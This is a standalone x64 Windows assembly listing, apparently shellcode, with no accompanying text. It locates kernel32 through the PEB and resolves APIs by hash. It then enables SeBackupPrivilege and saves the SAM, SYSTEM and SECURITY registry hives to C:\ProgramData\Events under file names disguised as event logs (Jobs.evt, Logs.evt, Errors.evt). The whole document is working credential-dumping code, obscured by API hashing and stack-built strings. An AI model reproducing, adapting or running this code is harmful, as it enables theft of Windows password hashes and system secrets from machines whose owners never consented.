start:
    cld
    push rbp
    push rbx
    push rdi
    push rsi
    push r12
    push r13
    push r14
    push r15
    mov rbp, rsp
    sub rsp, 1024
    and rsp, 0xFFFFFFFFFFFFFFF0

resolve_kernel32:
    mov rcx, 0x60
    mov r8, qword ptr gs:[rcx]
    mov rdi, [r8 + 0x18]
    mov rdi, [rdi + 0x30]

search_kernel32:
    mov rbx, [rdi + 0x10]
    mov rsi, [rdi + 0x40]
    mov rdi, [rdi]

    cmp byte ptr [rsi + 24], 0
    jne search_kernel32

    mov dl, 0x4b
    cmp byte ptr [rsi], dl
    jne search_kernel32

    mov r12, rbx

    mov rcx, r12
    mov r8d, 0xec0e4e8e
    call lookup_api
    mov [rbp - 8], rax

    mov rcx, r12
    mov r8d, 0x0ffd97fb
    call lookup_api
    mov [rbp - 16], rax

    mov rcx, r12
    mov r8d, 0x9fcf5965
    call lookup_api
    mov [rbp - 24], rax

    mov rcx, r12
    mov r8d, 0xc2ffb025
    call lookup_api
    mov [rbp - 32], rax

    mov rcx, r12
    mov r8d, 0x7b8f17e6
    call lookup_api
    mov [rbp - 40], rax

load_advapi32:
    mov rax, 0x3233697061766461
    mov [rbp - 256], rax
    mov eax, 0x6c6c642e
    mov [rbp - 248], eax
    mov byte ptr [rbp - 244], 0

    lea rcx, [rbp - 256]
    sub rsp, 32
    call [rbp - 8]
    add rsp, 32

    test rax, rax
    jz done

    mov r13, rax

    mov rcx, r13
    mov r8d, 0xa84aeb81
    call lookup_api
    mov [rbp - 48], rax

    mov rcx, r13
    mov r8d, 0x82559c31
    call lookup_api
    mov [rbp - 56], rax

    mov rcx, r13
    mov r8d, 0x35e273e6
    call lookup_api
    mov [rbp - 64], rax

    mov rcx, r13
    mov r8d, 0x591ea70f
    call lookup_api
    mov [rbp - 72], rax

    mov rcx, r13
    mov r8d, 0x97e8c2a2
    call lookup_api
    mov [rbp - 80], rax

    mov rcx, r13
    mov r8d, 0x24488a0f
    call lookup_api
    mov [rbp - 88], rax

enable_backup_privilege:
    sub rsp, 32
    call [rbp - 40]
    add rsp, 32

    mov rcx, rax
    mov edx, 0x28
    lea r8, [rbp - 96]
    sub rsp, 32
    call [rbp - 72]
    add rsp, 32

    test eax, eax
    jz create_directory

    mov rax, 0x70756b6361426553
    mov [rbp - 256], rax
    mov rax, 0x67656c6976697250
    mov [rbp - 248], rax
    mov byte ptr [rbp - 240], 0x65
    mov byte ptr [rbp - 239], 0

    xor rcx, rcx
    lea rdx, [rbp - 256]
    lea r8, [rbp - 124]
    sub rsp, 32
    call [rbp - 80]
    add rsp, 32

    test eax, eax
    jz close_token

    mov dword ptr [rbp - 128], 1
    mov dword ptr [rbp - 116], 2

    mov rcx, [rbp - 96]
    xor edx, edx
    lea r8, [rbp - 128]
    mov r9d, 16
    sub rsp, 48
    mov qword ptr [rsp + 32], 0
    mov qword ptr [rsp + 40], 0
    call [rbp - 88]
    add rsp, 48

close_token:
    mov rcx, [rbp - 96]
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32

create_directory:
    mov rax, 0x72676f72505c3a43
    mov [rbp - 256], rax
    mov rax, 0x455c617461446d61
    mov [rbp - 248], rax
    mov eax, 0x746e6576
    mov [rbp - 240], eax
    mov byte ptr [rbp - 236], 0x73
    mov byte ptr [rbp - 235], 0

    lea rcx, [rbp - 256]
    xor rdx, rdx
    sub rsp, 32
    call [rbp - 24]
    add rsp, 32

dump_jobs:
    mov rax, 0x72676f72505c3a43
    mov [rbp - 256], rax
    mov rax, 0x455c617461446d61
    mov [rbp - 248], rax
    mov rax, 0x6f4a5c73746e6576
    mov [rbp - 240], rax
    mov eax, 0x652e7362
    mov [rbp - 232], eax
    mov word ptr [rbp - 228], 0x7476
    mov byte ptr [rbp - 226], 0

    lea rcx, [rbp - 256]
    sub rsp, 32
    call [rbp - 32]
    add rsp, 32

    mov word ptr [rbp - 320], 0x4153
    mov byte ptr [rbp - 318], 0x4d
    mov byte ptr [rbp - 317], 0

    mov ecx, 0x80000002
    lea rdx, [rbp - 320]
    xor r8, r8
    mov r9d, 0x20019
    sub rsp, 48
    lea rax, [rbp - 104]
    mov [rsp + 32], rax
    call [rbp - 48]
    add rsp, 48

    test eax, eax
    jnz dump_logs

    mov rcx, [rbp - 104]
    lea rdx, [rbp - 256]
    xor r8, r8
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32

    mov rcx, [rbp - 104]
    sub rsp, 32
    call [rbp - 64]
    add rsp, 32

dump_logs:
    mov rax, 0x72676f72505c3a43
    mov [rbp - 256], rax
    mov rax, 0x455c617461446d61
    mov [rbp - 248], rax
    mov rax, 0x6f4c5c73746e6576
    mov [rbp - 240], rax
    mov eax, 0x652e7367
    mov [rbp - 232], eax
    mov word ptr [rbp - 228], 0x7476
    mov byte ptr [rbp - 226], 0

    lea rcx, [rbp - 256]
    sub rsp, 32
    call [rbp - 32]
    add rsp, 32

    mov eax, 0x54535953
    mov [rbp - 320], eax
    mov word ptr [rbp - 316], 0x4d45
    mov byte ptr [rbp - 314], 0

    mov ecx, 0x80000002
    lea rdx, [rbp - 320]
    xor r8, r8
    mov r9d, 0x20019
    sub rsp, 48
    lea rax, [rbp - 104]
    mov [rsp + 32], rax
    call [rbp - 48]
    add rsp, 48

    test eax, eax
    jnz dump_errors

    mov rcx, [rbp - 104]
    lea rdx, [rbp - 256]
    xor r8, r8
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32

    mov rcx, [rbp - 104]
    sub rsp, 32
    call [rbp - 64]
    add rsp, 32

dump_errors:
    mov rax, 0x72676f72505c3a43
    mov [rbp - 256], rax
    mov rax, 0x455c617461446d61
    mov [rbp - 248], rax
    mov rax, 0x72455c73746e6576
    mov [rbp - 240], rax
    mov rax, 0x7476652e73726f72
    mov [rbp - 232], rax
    mov byte ptr [rbp - 224], 0

    lea rcx, [rbp - 256]
    sub rsp, 32
    call [rbp - 32]
    add rsp, 32

    mov rax, 0x5954495255434553
    mov [rbp - 320], rax
    mov byte ptr [rbp - 312], 0

    mov ecx, 0x80000002
    lea rdx, [rbp - 320]
    xor r8, r8
    mov r9d, 0x20019
    sub rsp, 48
    lea rax, [rbp - 104]
    mov [rsp + 32], rax
    call [rbp - 48]
    add rsp, 48

    test eax, eax
    jnz done

    mov rcx, [rbp - 104]
    lea rdx, [rbp - 256]
    xor r8, r8
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32

    mov rcx, [rbp - 104]
    sub rsp, 32
    call [rbp - 64]
    add rsp, 32

done:
    cld
    mov rsp, rbp
    pop r15
    pop r14
    pop r13
    pop r12
    pop rsi
    pop rdi
    pop rbx
    pop rbp
    ret

lookup_api:
    push rbx
    push rdi
    push rsi
    push r12

    mov rbx, rcx
    mov eax, [rbx + 0x3C]
    mov edi, [rbx + rax + 0x88]
    add rdi, rbx

    mov ecx, [rdi + 0x18]
    mov eax, [rdi + 0x20]
    add rax, rbx
    mov r12, rax

lookup_loop:
    jecxz lookup_fail
    dec ecx

    mov esi, [r12 + rcx * 4]
    add rsi, rbx

    xor eax, eax
    xor edx, edx
calc_hash:
    lodsb
    test al, al
    jz check_hash
    ror edx, 13
    add edx, eax
    jmp calc_hash

check_hash:
    cmp edx, r8d
    jne lookup_loop

    mov eax, [rdi + 0x24]
    add rax, rbx
    movzx ecx, word ptr [rax + rcx * 2]

    mov eax, [rdi + 0x1C]
    add rax, rbx
    mov eax, [rax + rcx * 4]
    add rax, rbx

    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret

lookup_fail:
    xor rax, rax
    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret
